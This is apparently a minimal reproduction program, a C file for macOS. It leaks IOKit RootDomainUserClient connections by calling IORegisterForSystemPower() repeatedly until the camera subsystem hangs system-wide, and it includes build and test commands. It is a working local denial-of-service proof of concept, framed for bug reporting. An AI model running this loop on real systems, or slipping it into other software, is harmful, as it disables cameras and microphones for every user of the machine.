/*
 * repro_iokit_leak.c — Minimal reproduction of IOKit RootDomainUserClient exhaustion
 *
 * This program demonstrates that a single unprivileged userspace process can
 * exhaust the IOPMrootDomain UserClient pool by repeatedly calling
 * IORegisterForSystemPower() without releasing the connections. Once exhausted,
 * any new process attempting to initialize CoreMediaIO (camera subsystem) will
 * hang indefinitely in IOServiceOpen(), making all cameras and microphones
 * unavailable system-wide.
 *
 * Build:
 *   clang -o repro_iokit_leak repro_iokit_leak.c -framework IOKit -framework CoreFoundation
 *
 * Run:
 *   ./repro_iokit_leak          # Leak connections until camera breaks
 *   ./repro_iokit_leak 900      # Leak exactly 900 connections then test
 *
 * Verify (in another terminal):
 *   ioclasscount RootDomainUserClient    # Watch count climb
 *
 * Test camera (in another terminal):
 *   # This will hang once enough connections are leaked:
 *   swift -e 'import AVFoundation; print(AVCaptureDevice.DiscoverySession(deviceTypes: [.builtInWideAngleCamera], mediaType: .video, position: .unspecified).devices.count)'
 *
 * IMPORTANT: After running, kill this process to release leaked connections.
 *            Or reboot if the system is in a bad state.
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <IOKit/pwr_mgt/IOPMLib.h>
#include <CoreFoundation/CoreFoundation.h>

/* Callback required by IORegisterForSystemPower (never actually called in this repro) */
void power_callback(void *refcon, io_service_t service, natural_t messageType, void *messageArgument) {
    (void)refcon; (void)service; (void)messageType; (void)messageArgument;
}

int main(int argc, char *argv[]) {
    int target = 0;  /* 0 = leak until manually stopped */
    if (argc > 1) {
        target = atoi(argv[1]);
    }

    printf("IOKit RootDomainUserClient Leak Reproduction\n");
    printf("=============================================\n\n");

    /* Show baseline */
    printf("Baseline: run 'ioclasscount RootDomainUserClient' in another terminal.\n");
    printf("Then run a camera test to confirm cameras work before the leak.\n\n");

    if (target > 0) {
        printf("Will leak %d IOPMrootDomain connections, then pause.\n", target);
    } else {
        printf("Will leak connections continuously. Press Ctrl-C to stop.\n");
    }
    printf("Each connection calls IORegisterForSystemPower() without cleanup.\n\n");

    int count = 0;

    while (target == 0 || count < target) {
        IONotificationPortRef notifyPort = NULL;
        io_object_t notifier = 0;

        /* This is the leaking call — creates a RootDomainUserClient in the kernel.
         * Normal apps should call IODeregisterForSystemPower() to release it.
         * If they don't, the connection persists until the process exits.
         *
         * IORegisterForSystemPower returns an io_connect_t (Mach port handle).
         * Returns MACH_PORT_NULL (0) on failure, non-zero on success. */
        io_connect_t connect = IORegisterForSystemPower(
            NULL,           /* refcon */
            &notifyPort,    /* notification port (leaked) */
            power_callback, /* callback */
            &notifier       /* notifier (leaked) */
        );

        if (connect == MACH_PORT_NULL) {
            printf("\nIORegisterForSystemPower failed at connection #%d (returned MACH_PORT_NULL)\n", count + 1);
            printf("This may indicate the pool is exhausted.\n");
            break;
        }

        count++;

        if (count % 100 == 0) {
            printf("  Leaked %d connections...\n", count);
        }
    }

    printf("\n=============================================\n");
    printf("Leaked %d RootDomainUserClient connections.\n\n", count);
    printf("NOW TEST (in another terminal):\n");
    printf("  1. ioclasscount RootDomainUserClient\n");
    printf("     (should show baseline + %d)\n\n", count);
    printf("  2. Try camera discovery:\n");
    printf("     swift -e 'import AVFoundation; print(AVCaptureDevice.DiscoverySession(deviceTypes: [.builtInWideAngleCamera], mediaType: .video, position: .unspecified).devices.count)'\n");
    printf("     (will hang if pool is exhausted)\n\n");
    printf("Press Enter to release all connections (exit process)...\n");

    getchar();

    printf("Exiting — kernel will reclaim all leaked connections.\n");
    return 0;
}
